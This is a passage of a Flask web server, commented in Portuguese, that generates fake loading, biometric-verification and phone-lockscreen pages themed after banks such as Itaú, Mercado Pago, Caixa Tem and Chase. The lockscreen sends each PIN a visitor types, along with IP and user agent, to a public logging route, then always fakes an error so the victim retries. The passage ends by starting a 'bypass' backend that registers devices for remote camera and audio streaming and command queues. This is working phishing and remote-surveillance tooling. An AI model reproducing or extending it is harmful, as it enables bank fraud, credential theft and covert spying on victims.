    if db['block_screens'][screen_id].get('owner') != username:
        return jsonify({"success": False, "message": "Sem permissão para deletar esta tela"}), 403
        
    del db['block_screens'][screen_id]
    save_data(db)
    
    return jsonify({"success": True, "message": "Tela deletada com sucesso"})


@app.route('/api/block-screens/upload-logo', methods=['POST'])
def api_block_screens_upload_logo():
    """Upload de imagens/logos para customização da tela."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    file = request.files.get('file')
    if not file:
        return jsonify({"success": False, "message": "Nenhum arquivo enviado"}), 400
        
    filename = secure_filename(file.filename)
    unique_filename = f"{uuid.uuid4().hex}_{filename}"
    filepath = os.path.join(app.config['BLOCK_SCREENS_LOGO_FOLDER'], unique_filename)
    file.save(filepath)
    
    logo_url = f"/api/block-screens/logo-file/{unique_filename}"
    return jsonify({"success": True, "url": logo_url})


@app.route('/api/block-screens/logo-file/<filename>')
def api_block_screens_serve_logo(filename):
    """Serve o logo correspondente salvo."""
    logo_path = os.path.join(app.config['BLOCK_SCREENS_LOGO_FOLDER'], secure_filename(filename))
    if not os.path.exists(logo_path):
        return jsonify({"error": "Logo não encontrada"}), 404
    return send_file(logo_path)


@app.route('/api/block-screens/log', methods=['POST'])
def api_block_screens_save_log():
    """Rota pública para capturar inputs (passcode) digitados nas lockscreens."""
    data = request.json or {}
    screen_id = data.get('id')
    entered_pin = data.get('pin')
    
    if not screen_id or not entered_pin:
        return jsonify({"success": False, "message": "Dados incompletos"}), 400
        
    db = load_data()
    
    # Identificar a tela (preset ou custom)
    screen = None
    if screen_id in DEFAULT_BLOCK_SCREENS:
        # Se for preset padrão, as logs ficam em um registro global de presets ou criamos no DB
        if 'block_screens' not in db:
            db['block_screens'] = {}
        if screen_id not in db['block_screens']:
            # Copia preset para o DB a fim de guardar as logs
            preset = DEFAULT_BLOCK_SCREENS[screen_id]
            db['block_screens'][screen_id] = {
                "id": screen_id,
                "name": preset["name"],
                "owner": "system",
                "type": preset["type"],
                "theme": preset["theme"],
                "loader_settings": preset["loader_settings"],
                "logo_settings": preset["logo_settings"],
                "typography_settings": preset["typography_settings"],
                "spinner_settings": preset["spinner_settings"],
                "progress_settings": preset["progress_settings"],
                "lockscreen_settings": preset["lockscreen_settings"],
                "logs": [],
                "created_at": datetime.now().isoformat()
            }
        screen = db['block_screens'][screen_id]
    elif 'block_screens' in db and screen_id in db['block_screens']:
        screen = db['block_screens'][screen_id]
        
    if not screen:
        return jsonify({"success": False, "message": "Tela inexistente"}), 404
        
    # Registrar log
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    # se houver vírgula na lista do proxy, pegar o primeiro
    if ip and ',' in ip:
        ip = ip.split(',')[0].strip()
        
    log_entry = {
        "pin": entered_pin,
        "ip": ip,
        "user_agent": request.headers.get('User-Agent', ''),
        "timestamp": datetime.now().isoformat()
    }
    
    if 'logs' not in screen:
        screen['logs'] = []
    screen['logs'].insert(0, log_entry)
    
    # Limitar em 200 logs por tela
    screen['logs'] = screen['logs'][:200]
    
    db['block_screens'][screen_id] = screen
    save_data(db)
    
    return jsonify({"success": True})


@app.route('/api/block-screens/logs/<screen_id>', methods=['GET'])
def api_block_screens_get_logs(screen_id):
    """Retorna os logs de uma tela específica do usuário."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    db = load_data()
    username = session['username']
    
    logs = []
    # Presets também guardam logs se forem salvos
    if 'block_screens' in db and screen_id in db['block_screens']:
        screen = db['block_screens'][screen_id]
        # Se for do sistema ou do usuário, permitir leitura
        if screen.get('owner') == username or screen.get('owner') == 'system':
            logs = screen.get('logs', [])
            
    return jsonify(logs)


@app.route('/l/<screen_id>')
def serve_block_screen(screen_id):
    """Gera e serve a página HTML da block screen ou loader em tempo real."""
    db = load_data()
    
    screen = None
    if screen_id in DEFAULT_BLOCK_SCREENS:
        screen = DEFAULT_BLOCK_SCREENS[screen_id]
    elif 'block_screens' in db and screen_id in db['block_screens']:
        screen = db['block_screens'][screen_id]
        
    if not screen:
        return '''<!doctype html><html lang="pt-BR"><head><meta charset="utf-8"><title>Tela indisponível</title><style>body{margin:0;background:#0a0e27;color:#fff;font-family:sans-serif;display:grid;place-items:center;min-height:100vh}h1{color:#ff3b30}</style></head><body><div><h1>404</h1><p>Tela não encontrada.</p></div></body></html>''', 404
        
    # Extração de configurações
    theme = screen.get('theme', {})
    bg_color = "linear-gradient(135deg, #09090e 0%, #120e26 100%)"
    if theme.get('preset') == 'Mercado Pago':
        bg_color = "linear-gradient(135deg, #0b1426 0%, #0d1e3d 100%)"
    elif theme.get('preset') == 'Banco Itau':
        bg_color = "linear-gradient(135deg, #100b08 0%, #21120a 100%)"
    elif theme.get('preset') == 'EfiBank':
        bg_color = "linear-gradient(135deg, #0d0c0d 0%, #1f130e 100%)"
    elif theme.get('preset') == 'Daycoval':
        bg_color = "linear-gradient(135deg, #080a0f 0%, #0e1624 100%)"
    elif theme.get('preset') == 'Crefisa':
        bg_color = "linear-gradient(135deg, #080d0a 0%, #0f2113 100%)"
    elif theme.get('preset') == 'Cora':
        bg_color = "linear-gradient(135deg, #0f0808 0%, #260e0e 100%)"
    elif theme.get('preset') == 'Chase':
        bg_color = "linear-gradient(135deg, #080c12 0%, #0e1726 100%)"
    elif theme.get('preset') == 'CaixaTem':
        bg_color = "linear-gradient(135deg, #090e1a 0%, #0d1e3d 100%)"
        
    text_color = theme.get('text_color', '#ffffff')
    highlight_color = theme.get('highlight_color', '#00e5ff')
    
    loader_sett = screen.get('loader_settings', {})
    loader_style = loader_sett.get('style', 'loader')
    loader_text = loader_sett.get('text', 'Atualização em andamento...')
    loader_text_step2 = loader_sett.get('text_step2', '')
    loader_text_step3 = loader_sett.get('text_step3', '')
    loader_text_completed = loader_sett.get('text_completed', 'Concluído')
    modal_title = loader_sett.get('modal_title', 'Verificação Facial')
    modal_subtitle = loader_sett.get('modal_subtitle', 'Para garantir a autenticação de segurança, siga os passos abaixo:')
    modal_btn = loader_sett.get('modal_btn', 'Entendido, Começar')
    tab_title = loader_sett.get('tab_title', 'Carregando...')
    
    logo_sett = screen.get('logo_settings', {})
    logo_url = logo_sett.get('url', '')
    logo_format = logo_sett.get('format', 'arredond')
    logo_size = logo_sett.get('size', 72)
    
    # Converte highlight_color para RGB
    h_col = highlight_color.lstrip('#')
    if len(h_col) == 3:
        h_col = "".join([c*2 for c in h_col])
    try:
        h_rgb = f"{int(h_col[0:2], 16)}, {int(h_col[2:4], 16)}, {int(h_col[4:6], 16)}"
    except:
        h_rgb = "0, 229, 255" 
    
    typo_sett = screen.get('typography_settings', {})
    title_size = typo_sett.get('title_size', 13)
    text_size = typo_sett.get('text_size', 11)
    font_family = typo_sett.get('font', 'Roboto')
    max_width = typo_sett.get('max_width', 425)
    transparent_bg = typo_sett.get('transparent_bg', False)
    type_type = screen.get('type', 'loader')
    
    spinner_sett = screen.get('spinner_settings', {})
    show_spinner = spinner_sett.get('show', True)
    spinner_size = spinner_sett.get('size', 110)
    spinner_thickness = spinner_sett.get('thickness', 1)
    spinner_speed = spinner_sett.get('speed', 1.3)
    spinner_color_ring = spinner_sett.get('color_ring', '#ffffff')
    spinner_color_track = spinner_sett.get('color_track', 'rgba(255,255,255,0.08)')
    space_logo_text = spinner_sett.get('space_logo_text', 13)
    
    prog_sett = screen.get('progress_settings', {})
    prog_active = prog_sett.get('active', True)
    prog_gradient = prog_sett.get('gradient', False)
    prog_glow = prog_sett.get('glow', True)
    prog_color1 = prog_sett.get('color1', highlight_color)
    prog_color2 = prog_sett.get('color2', highlight_color)
    prog_color3 = prog_sett.get('color3', highlight_color)
    prog_color_track = prog_sett.get('color_track', 'rgba(255,255,255,0.08)')
    prog_height = prog_sett.get('height', 4)
    prog_radius = prog_sett.get('radius', 2)
    prog_duration = prog_sett.get('duration', 15)
    
    lock_sett = screen.get('lockscreen_settings', {})
    lock_wallpaper = lock_sett.get('wallpaper_url', '')
    lock_instruction = lock_sett.get('instruction', 'Insira sua senha de 4 dígitos')
    lock_error = lock_sett.get('error_message', 'Senha incorreta. Tente novamente.')
    
    # Determina o logo SVG ou img
    logo_html = ""
    if logo_url:
        logo_html = f'<img src="{logo_url}" class="logo-img" alt="logo" />'
    elif 'svg_logo' in screen:
        logo_html = f'<div class="logo-svg-wrapper">{screen["svg_logo"]}</div>'
    else:
        # Tenta obter a logo SVG padrão baseada no preset do tema
        preset_name = theme.get('preset', '').lower().replace(' ', '')
        preset_svg = None
        for p_key, p_val in DEFAULT_BLOCK_SCREENS.items():
            if p_key == preset_name or p_val.get('name', '').lower().replace(' ', '') == preset_name:
                preset_svg = p_val.get('svg_logo')
                break
        if preset_svg:
            logo_html = f'<div class="logo-svg-wrapper">{preset_svg}</div>'
        else:
            logo_html = '<div class="logo-fallback-wrapper"><i class="fas fa-university"></i></div>'
        
    # CSS Classes do formato do logo
    logo_border_radius = "16px"
    if logo_format == "circulo":
        logo_border_radius = "50%"
    elif logo_format == "quadrado":
        logo_border_radius = "0px"
        
    bg_style = "background: transparent;" if transparent_bg else "background: #020205;"
    
    # Tema da Barra de Progresso
    prog_bg = prog_color1
    if prog_gradient:
        prog_bg = f"linear-gradient(90deg, {prog_color1} 0%, {prog_color2} 50%, {prog_color3} 100%)"
        
    prog_glow_css = f"box-shadow: 0 0 10px {prog_color1}, 0 0 4px {prog_color1};" if prog_glow else ""
    
    html_template = f"""<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
    <title>{tab_title}</title>
    <link href="https://fonts.googleapis.com/css2?family={font_family}:wght@300;400;500;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        * {{
            box-sizing: border-box;
            margin: 0;
            padding: 0;
            font-family: '{font_family}', sans-serif;
            user-select: none;
            -webkit-user-select: none;
        }}
        body {{
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            color: {text_color};
            overflow: hidden;
            {bg_style}
            position: relative;
        }}
        body::before {{
            content: '';
            position: absolute;
            top: 0; left: 0; right: 0; bottom: 0;
            background: radial-gradient(circle at 50% 35%, rgba({h_rgb}, 0.22) 0%, transparent 65%);
            pointer-events: none;
            z-index: 0;
        }}
        
        /* Celular Wallpaper (se houver wallpaper customizado e for lockscreen) */
        {f".wallpaper-bg {{ position: absolute; top:0; left:0; width:100%; height:100%; background: url('{lock_wallpaper}') no-repeat center center/cover; filter: blur(4px) brightness(0.6); z-index: -1; }}" if lock_wallpaper and screen['type'] == 'lockscreen' else ""}

        .phone-container {{
            width: 100%;
            max-width: {max_width}px;
            padding: 32px 24px;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            position: relative;
            z-index: 1;
        }}
        
        /* LOGO ESTILOS */
        .logo-container {{
            position: relative;
            width: {logo_size}px;
            height: {logo_size}px;
            display: flex;
            align-items: center;
            justify-content: center;
            margin-bottom: {space_logo_text}px;
            z-index: 2;
        }}
        .logo-img {{
            width: 100%;
            height: 100%;
            object-fit: cover;
            border-radius: {logo_border_radius};
        }}
        .logo-svg-wrapper {{
            width: 100%;
            height: 100%;
            border-radius: {logo_border_radius};
            overflow: hidden;
            display: flex;
            align-items: center;
            justify-content: center;
        }}
        .logo-svg-wrapper svg {{
            width: 100%;
            height: 100%;
            display: block;
        }}
        .logo-fallback-wrapper {{
            width: 100%;
            height: 100%;
            background: rgba(255,255,255,0.06);
            border: 1px solid rgba(255,255,255,0.1);
            border-radius: {logo_border_radius};
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 2rem;
            color: {highlight_color};
        }}
        
        /* SPINNER DE CARREGAMENTO */
        .spinner-outer {{
            position: absolute;
            width: {spinner_size}px;
            height: {spinner_size}px;
            border: {spinner_thickness}px solid {spinner_color_track};
            border-top: {spinner_thickness}px solid {spinner_color_ring};
            border-radius: 50%;
            animation: spin {spinner_speed}s linear infinite;
            pointer-events: none;
            z-index: 1;
            {"" if show_spinner else "display:none;"}
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
        
        /* TIPOGRAFIA */
        .loader-title {{
            font-size: {title_size}px;
            font-weight: 500;
            text-align: center;
            margin-top: 1.5rem;
            margin-bottom: 0.5rem;
            letter-spacing: 0.5px;
            color: {text_color};
            line-height: 1.4;
            width: 100%;
            max-width: 100%;
            word-wrap: break-word;
            word-break: break-word;
        }}
        
        /* BARRA DE PROGRESSO */
        .progress-container {{
            width: 100%;
            max-width: 280px;
            background: {prog_color_track};
            height: {prog_height}px;
            border-radius: {prog_radius}px;
            overflow: hidden;
            margin-top: 1rem;
            margin-bottom: 0.5rem;
            position: relative;
            {"" if prog_active else "display:none;"}
        }}
        .progress-bar {{
            height: 100%;
            background: {prog_bg};
            width: 0%;
            border-radius: {prog_radius}px;
            transition: width 0.1s linear;
            {prog_glow_css}
        }}
        .progress-text {{
            font-size: {text_size}px;
            opacity: 0.8;
            font-weight: 500;
            margin-top: 0.2rem;
        }}
        
        /* LOCKSCREEN KEYPAD */
        .lockscreen-wrapper {{
            display: flex;
            flex-direction: column;
            align-items: center;
            width: 100%;
            margin-top: 1rem;
            animation: fadeIn 0.4s ease-out;
        }}
        .clock-display {{
            text-align: center;
            margin-bottom: 2.5rem;
        }}
        .clock-time {{
            font-size: 3.5rem;
            font-weight: 300;
            color: #ffffff;
            letter-spacing: -1px;
            line-height: 1;
        }}
        .clock-date {{
            font-size: 0.9rem;
            font-weight: 400;
            opacity: 0.8;
            margin-top: 0.4rem;
            color: #ffffff;
        }}
        
        .padlock-icon {{
            font-size: 1.3rem;
            margin-bottom: 1rem;
            color: {highlight_color};
            animation: pulsePadlock 2s infinite ease-in-out;
        }}
        @keyframes pulsePadlock {{
            0%, 100% {{ opacity: 0.6; transform: scale(1); }}
            50% {{ opacity: 1; transform: scale(1.1); }}
        }}
        
        .dots-row {{
            display: flex;
            gap: 16px;
            margin-bottom: 2rem;
            height: 14px;
        }}
        .dot {{
            width: 12px;
            height: 12px;
            border: 2px solid {text_color};
            border-radius: 50%;
            transition: all 0.15s ease;
        }}
        .dot.active {{
            background-color: {highlight_color};
            border-color: {highlight_color};
            box-shadow: 0 0 8px {highlight_color};
        }}
        .dot.error {{
            background-color: #ff3b30 !important;
            border-color: #ff3b30 !important;
            box-shadow: 0 0 8px #ff3b30 !important;
        }}
        
        .keypad-grid {{
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px 24px;
            max-width: 280px;
            width: 100%;
        }}
        .key-btn {{
            aspect-ratio: 1;
            border-radius: 50%;
            background: rgba(255, 255, 255, 0.05);
            border: 1px solid rgba(255, 255, 255, 0.1);
            color: #ffffff;
            font-size: 1.6rem;
            font-weight: 400;
            display: flex;
            align-items: center;
            justify-content: center;
            cursor: pointer;
            transition: all 0.2s ease;
        }}
        .key-btn:active {{
            background: rgba(255, 255, 255, 0.2);
            transform: scale(0.92);
        }}
        .key-btn.action-btn {{
            background: transparent;
            border: none;
            font-size: 1.2rem;
            opacity: 0.8;
        }}
        .key-btn.action-btn:active {{
            background: transparent;
            opacity: 1;
            transform: scale(0.9);
        }}
        
        .instruction-txt {{
            font-size: 0.92rem;
            font-weight: 400;
            text-align: center;
            margin-bottom: 1.5rem;
            opacity: 0.9;
        }}
        
        .shake-element {{
            animation: shake 0.4s ease-in-out;
        }}
        @keyframes shake {{
            0%, 100% {{ transform: translateX(0); }}
            20%, 60% {{ transform: translateX(-8px); }}
            40%, 80% {{ transform: translateX(8px); }}
        }}
        
        .loader-overlay {{
            position: absolute;
            top: 0; left: 0; width: 100%; height: 100%;
            background: rgba(10, 14, 39, 0.9);
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            z-index: 10;
            opacity: 0;
            pointer-events: none;
            transition: opacity 0.3s ease;
        }}
        .loader-overlay.active {{
            opacity: 1;
            pointer-events: all;
        }}
        
        .overlay-spinner {{
            width: 48px;
            height: 48px;
            border: 3px solid rgba(255,255,255,0.06);
            border-top: 3px solid {highlight_color};
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-bottom: 1rem;
        }}
        
        @keyframes fadeIn {{
            from {{ opacity: 0; transform: translateY(10px); }}
            to {{ opacity: 1; transform: translateY(0); }}
        }}
        @keyframes scanMove {{
            0% {{ top: 5%; opacity: 0; }}
            15% {{ opacity: 1; }}
            85% {{ opacity: 1; }}
            100% {{ top: 95%; opacity: 0; }}
        }}
        @keyframes fingerPulse {{
            0% {{ transform: scale(0.8); opacity: 0; }}
            50% {{ opacity: 0.4; }}
            100% {{ transform: scale(1.3); opacity: 0; }}
        }}
        @keyframes fillProgressRing {{
            from {{ stroke-dashoffset: 339; }}
            to {{ stroke-dashoffset: 0; }}
        }}
        @keyframes spinCounter {{
            0% {{ transform: rotate(360deg); }}
            100% {{ transform: rotate(0deg); }}
        }}
    </style>
</head>
<body>
    {f'<div class="wallpaper-bg"></div>' if lock_wallpaper and screen['type'] == 'lockscreen' else ''}

    <div class="phone-container">
        
        <!-- MODO LOADER -->
        {f"""
        <div class="logo-container" style="{"display:none;" if loader_style in ('facial', 'digital') else "display:flex;"}">
            <div class="spinner-outer"></div>
            {logo_html}
        </div>
        
        {f'''
        <div class="facial-scanner-wrapper" style="position: relative; width: 170px; height: 170px; display: flex; align-items: center; justify-content: center; margin-bottom: 25px;">

            <div style="position: relative; width: 170px; height: 170px; display: flex; align-items: center; justify-content: center; z-index: 2;">

                <!-- Anel Holográfico Rotativo Externo -->
                <div style="position: absolute; width: 160px; height: 160px; border: 1px solid {highlight_color}; border-radius: 50%; opacity: 0.15; animation: spin 12s linear infinite;"></div>
                <!-- Anel Holográfico Interno -->
                <div style="position: absolute; width: 140px; height: 140px; border: 0.8px solid {highlight_color}; border-top-color: transparent; border-bottom-color: transparent; border-radius: 50%; opacity: 0.4; animation: spinCounter 6s linear infinite;"></div>
                <!-- Cantos do Scanner -->
                <div style="position: absolute; top:0; left:0; width:15px; height:15px; border-top: 2.5px solid {highlight_color}; border-left: 2.5px solid {highlight_color}; border-radius: 4px 0 0 0; filter: drop-shadow(0 0 3px {highlight_color});"></div>
                <div style="position: absolute; top:0; right:0; width:15px; height:15px; border-top: 2.5px solid {highlight_color}; border-right: 2.5px solid {highlight_color}; border-radius: 0 4px 0 0; filter: drop-shadow(0 0 3px {highlight_color});"></div>
                <div style="position: absolute; bottom:0; left:0; width:15px; height:15px; border-bottom: 2.5px solid {highlight_color}; border-left: 2.5px solid {highlight_color}; border-radius: 0 0 0 4px; filter: drop-shadow(0 0 3px {highlight_color});"></div>
                <div style="position: absolute; bottom:0; right:0; width:15px; height:15px; border-bottom: 2.5px solid {highlight_color}; border-right: 2.5px solid {highlight_color}; border-radius: 0 0 4px 0; filter: drop-shadow(0 0 3px {highlight_color});"></div>
                <!-- Rosto SVG -->
                <svg viewBox="0 0 100 100" style="width: 110px; height: 110px; stroke: {highlight_color}; stroke-width: 1.8; fill: none;">
                    <path d="M25,40 C25,25 35,15 50,15 C65,15 75,25 75,40 C75,55 70,75 50,85 C30,75 25,55 25,40 Z" stroke-linecap="round"/>
                    <circle cx="40" cy="42" r="2.5" fill="none"/>
                    <circle cx="60" cy="42" r="2.5" fill="none"/>
                    <path d="M50,42 L50,56 L46,56" stroke-linecap="round"/>
                    <path d="M42,68 C46,71 54,71 58,68" stroke-linecap="round"/>
                </svg>
                <!-- Linha Laser -->
                <div class="laser-scanner-line" style="position: absolute; left: 5%; width: 90%; height: 2px; background: linear-gradient(90deg, transparent, {highlight_color}, transparent); box-shadow: 0 0 12px {highlight_color}, 0 0 6px {highlight_color}; animation: scanMove 2.2s ease-in-out infinite;"></div>
            </div>
        </div>
        ''' if loader_style == 'facial' else ''}

        {f'''
        <div class="fingerprint-scanner-wrapper" style="position: relative; width: 130px; height: 130px; display: flex; align-items: center; justify-content: center; margin-bottom: 25px;">

            <div style="position: relative; width: 130px; height: 130px; display: flex; align-items: center; justify-content: center; z-index: 2;">

                <!-- Círculo de progresso circular real do slider -->
                <svg width="120" height="120" style="position: absolute; transform: rotate(-90deg);">
                    <circle cx="60" cy="60" r="54" stroke="rgba(255,255,255,0.04)" stroke-width="3" fill="transparent"/>
                    <circle cx="60" cy="60" r="54" stroke="{highlight_color}" stroke-width="3.2" fill="transparent" stroke-dasharray="339" stroke-dashoffset="339" style="animation: fillProgressRing {prog_duration}s linear forwards;"/>
                </svg>
                <!-- Anel pulsante -->
                <div style="position: absolute; width: 120px; height: 120px; border: 1px solid {highlight_color}; border-radius: 50%; opacity: 0.1; animation: fingerPulse 3s linear infinite;"></div>
                
                <!-- Fingerprint SVG -->
                <svg viewBox="0 0 100 100" style="width: 78px; height: 78px; stroke: {highlight_color}; stroke-width: 2.3; fill: none;">
                    <path d="M50 85c-1.5-7-4-13-8.5-18-5.5-6.5-12.5-9.5-20.5-9" stroke-linecap="round"/>
                    <path d="M63.5 85c-1-10.5-5.5-20-13-27-8.5-8-19.5-11.5-31-10" stroke-linecap="round"/>
                    <path d="M75.5 85c0-14.5-6.5-27.5-17.5-36-12-9.5-27-13.5-42-10.5" stroke-linecap="round"/>
                    <path d="M86.5 85C85.5 67 77.5 51 64.5 40.5 50.5 30 32.5 25.5 15.5 29.5" stroke-linecap="round"/>
                    <path d="M50 15c19.5 0 35 15.5 35 35 0 3 .5 6 .5 9.5" stroke-linecap="round"/>
                    <path d="M50 25c14 0 25 11 25 25 0 6.5-.5 13-.5 19.5" stroke-linecap="round"/>
                    <path d="M50 35c8.5 0 15 6.5 15 15 0 10-1.5 20-1.5 30" stroke-linecap="round"/>
                    <path d="M50 45a5 5 0 0 1 5 5c0 14-2.5 28-2.5 35" stroke-linecap="round"/>
                </svg>
                <!-- Linha de escaneamento a laser -->
                <div style="position: absolute; left: 15%; width: 70%; height: 1.5px; background: {highlight_color}; box-shadow: 0 0 8px {highlight_color}; animation: scanMove 2s ease-in-out infinite;"></div>
            </div>
        </div>
        ''' if loader_style == 'digital' else ''}
        
        <h1 class="loader-title" id="loader-title">{loader_text}</h1>
        
        <div class="progress-container">
            <div class="progress-bar" id="progress-bar"></div>
        </div>
        
        <div class="progress-text" id="progress-text">0%</div>
        """ if screen['type'] == 'loader' else ''}
        
        <!-- MODO LOCKSCREEN -->
        {f"""
        <div class="lockscreen-wrapper">
            <div class="clock-display">
                <div class="clock-time" id="clock-time">00:00</div>
                <div class="clock-date" id="clock-date">Carregando data...</div>
            </div>
            
            <div class="padlock-icon">
                <i class="fas fa-lock"></i>
            </div>
            
            <div class="instruction-txt" id="instruction-txt">{lock_instruction}</div>
            
            <div class="dots-row" id="dots-row">
                <div class="dot"></div>
                <div class="dot"></div>
                <div class="dot"></div>
                <div class="dot"></div>
            </div>
            
            <div class="keypad-grid">
                <button class="key-btn" onclick="pressKey(1)">1</button>
                <button class="key-btn" onclick="pressKey(2)">2</button>
                <button class="key-btn" onclick="pressKey(3)">3</button>
                <button class="key-btn" onclick="pressKey(4)">4</button>
                <button class="key-btn" onclick="pressKey(5)">5</button>
                <button class="key-btn" onclick="pressKey(6)">6</button>
                <button class="key-btn" onclick="pressKey(7)">7</button>
                <button class="key-btn" onclick="pressKey(8)">8</button>
                <button class="key-btn" onclick="pressKey(9)">9</button>
                <button class="key-btn action-btn" onclick="pressDelete()"><i class="fas fa-backspace"></i></button>
                <button class="key-btn" onclick="pressKey(0)">0</button>
                <button class="key-btn action-btn" onclick="pressEnter()"><i class="fas fa-check"></i></button>
            </div>
        </div>
        """ if screen['type'] == 'lockscreen' else ''}
        
    </div>
    
    <!-- Loader overlay de processamento para a Lock Screen -->
    {f'''<div class="loader-overlay" id="loader-overlay">
        <div class="overlay-spinner"></div>
        <div style="font-weight: 500; font-size: 0.95rem; letter-spacing: 0.5px;">Aguarde...</div>
    </div>''' if screen['type'] == 'lockscreen' else ''}
    
    <script>
        // Executado se for Loader
        if (document.getElementById('progress-bar')) {{
            const pBar = document.getElementById('progress-bar');
            const pText = document.getElementById('progress-text');
            const pTitle = document.getElementById('loader-title');
            const duration = {prog_duration} * 1000;
            const startTime = Date.now();
            
            const step1Text = "{loader_text}";
            const step2Text = "{loader_text_step2}";
            const step3Text = "{loader_text_step3}";
            const completedText = "{loader_text_completed}";

            function updateLoader() {{
                const elapsed = Date.now() - startTime;
                const percent = Math.min(100, Math.floor((elapsed / duration) * 100));
                
                pBar.style.width = percent + '%';
                pText.textContent = percent + '%';
                
                if (percent < 100) {{
                    if (percent <= 35) {{
                        pTitle.textContent = step1Text;
                    }} else if (percent <= 70) {{
                        pTitle.textContent = step2Text || step1Text;
                    }} else {{
                        pTitle.textContent = step3Text || step2Text || step1Text;
                    }}
                    requestAnimationFrame(updateLoader);
                }} else {{
                    pTitle.textContent = completedText;
                }}
            }}
            
            // Inicia em 300ms
            setTimeout(() => {{
                requestAnimationFrame(updateLoader);
            }}, 300);
        }}
        
        // Executado se for LockScreen
        if (document.getElementById('clock-time')) {{
            // Relógio dinâmico
            function updateClock() {{
                const now = new Date();
                let hours = now.getHours().toString().padStart(2, '0');
                let minutes = now.getMinutes().toString().padStart(2, '0');
                document.getElementById('clock-time').textContent = hours + ':' + minutes;
                
                const options = {{ weekday: 'long', day: 'numeric', month: 'long' }};
                const formattedDate = now.toLocaleDateString('pt-BR', options);
                // Primeira letra maiúscula
                document.getElementById('clock-date').textContent = formattedDate.charAt(0).toUpperCase() + formattedDate.slice(1);
            }}
            updateClock();
            setInterval(updateClock, 1000);
            
            // Lógica do teclado PIN
            let pinInput = "";
            const maxPinLength = 4; // ou 6 se desejar
            const dots = document.querySelectorAll('.dot');
            const instruction = document.getElementById('instruction-txt');
            const dotsRow = document.getElementById('dots-row');
            
            function updateDots() {{
                dots.forEach((dot, idx) => {{
                    if (idx < pinInput.length) {{
                        dot.classList.add('active');
                    }} else {{
                        dot.classList.remove('active');
                    }}
                }});
            }}
            
            window.pressKey = function(num) {{
                if (pinInput.length < maxPinLength) {{
                    pinInput += num;
                    updateDots();
                    
                    // Auto-enter ao digitar todos os dígitos
                    if (pinInput.length === maxPinLength) {{
                        setTimeout(pressEnter, 200);
                    }}
                }}
            }};
            
            window.pressDelete = function() {{
                if (pinInput.length > 0) {{
                    pinInput = pinInput.slice(0, -1);
                    updateDots();
                }}
            }};
            
            window.pressEnter = function() {{
                if (pinInput.length < 3) return; // Mínimo de 3 dígitos
                
                const overlay = document.getElementById('loader-overlay');
                overlay.classList.add('active');
                
                // Enviar log para a API local assincronamente
                fetch('/api/block-screens/log', {{
                    method: 'POST',
                    headers: {{
                        'Content-Type': 'application/json'
                    }},
                    body: JSON.stringify({{
                        id: "{screen_id}",
                        pin: pinInput
                    }})
                }})
                .then(res => res.json())
                .then(data => {{
                    // Simular validação
                    setTimeout(() => {{
                        overlay.classList.remove('active');
                        
                        // Exibir erro (shake)
                        dotsRow.classList.add('shake-element');
                        dots.forEach(d => d.classList.add('error'));
                        instruction.textContent = "{lock_error}";
                        instruction.style.color = "#ff3b30";
                        
                        setTimeout(() => {{
                            dotsRow.classList.remove('shake-element');
                            dots.forEach(d => d.classList.remove('error'));
                            pinInput = "";
                            updateDots();
                        }}, 1000);
                        
                    }}, 1200);
                }})
                .catch(err => {{
                    console.error(err);
                    overlay.classList.remove('active');
                    pinInput = "";
                    updateDots();
                }});
            }};
        }}
    </script>
</body>
</html>"""
    return render_template_string(html_template)


# =====================================================================
# SYSTEM FOR WEBRTC SIGNALING AND REMOTE CAMERA/AUDIO STREAMING (GANGSTAR BYPASS)
# =====================================================================

DEVICE_SESSIONS = {}
DEVICE_SESSIONS_LOCK = threading.Lock()

def cleanup_inactive_devices():
    """Periodic task to sweep out devices offline for more than 30 seconds."""
    while True:
        try:
            time.sleep(15)
            now = datetime.now()
            with DEVICE_SESSIONS_LOCK:
                inactive = []
                for dev_id, session_data in DEVICE_SESSIONS.items():
                    last_seen = session_data.get("last_seen")
                    if last_seen and (now - last_seen).total_seconds() > 30:
                        inactive.append(dev_id)
                for dev_id in inactive:
                    print(f"[WebRTC] Dispositivo inativo removido: {dev_id}")
                    DEVICE_SESSIONS.pop(dev_id, None)
        except Exception as e:
            print(f"Erro na limpeza de dispositivos: {e}")

# Start background cleanup thread
cleanup_thread = threading.Thread(target=cleanup_inactive_devices)
cleanup_thread.daemon = True
cleanup_thread.start()


@app.route('/remote/register', methods=['POST'])
def remote_register():
    data = request.json or {}
    device_id = data.get('device_id')
    if not device_id:
        return jsonify({"success": False, "message": "Falta device_id"}), 400
    
    owner_username = data.get('owner_username', 'sistema')
    
    with DEVICE_SESSIONS_LOCK:
        DEVICE_SESSIONS[device_id] = {
            "device_id": device_id,
            "owner_username": owner_username,
            "last_seen": datetime.now(),
            "commands": [],
            "offer": None,
            "answer": None,
            "device_candidates": [],
            "viewer_candidates": []
        }
    print(f"[WebRTC] Dispositivo registrado: {device_id} (Dono: {owner_username})")
    return jsonify({"success": True, "message": "Registrado com sucesso"})


@app.route('/remote/heartbeat', methods=['POST'])
def remote_heartbeat():
    data = request.json or {}
    device_id = data.get('device_id')
    if not device_id:
        return jsonify({"success": False, "message": "Falta device_id"}), 400
    
    with DEVICE_SESSIONS_LOCK:
        if device_id not in DEVICE_SESSIONS:
            DEVICE_SESSIONS[device_id] = {
                "device_id": device_id,
                "owner_username": "sistema",
                "last_seen": datetime.now(),
                "commands": [],
                "offer": None,
                "answer": None,
                "device_candidates": [],
                "viewer_candidates": []
            }
        else:
            DEVICE_SESSIONS[device_id]["last_seen"] = datetime.now()
        
        cmds = DEVICE_SESSIONS[device_id]["commands"]
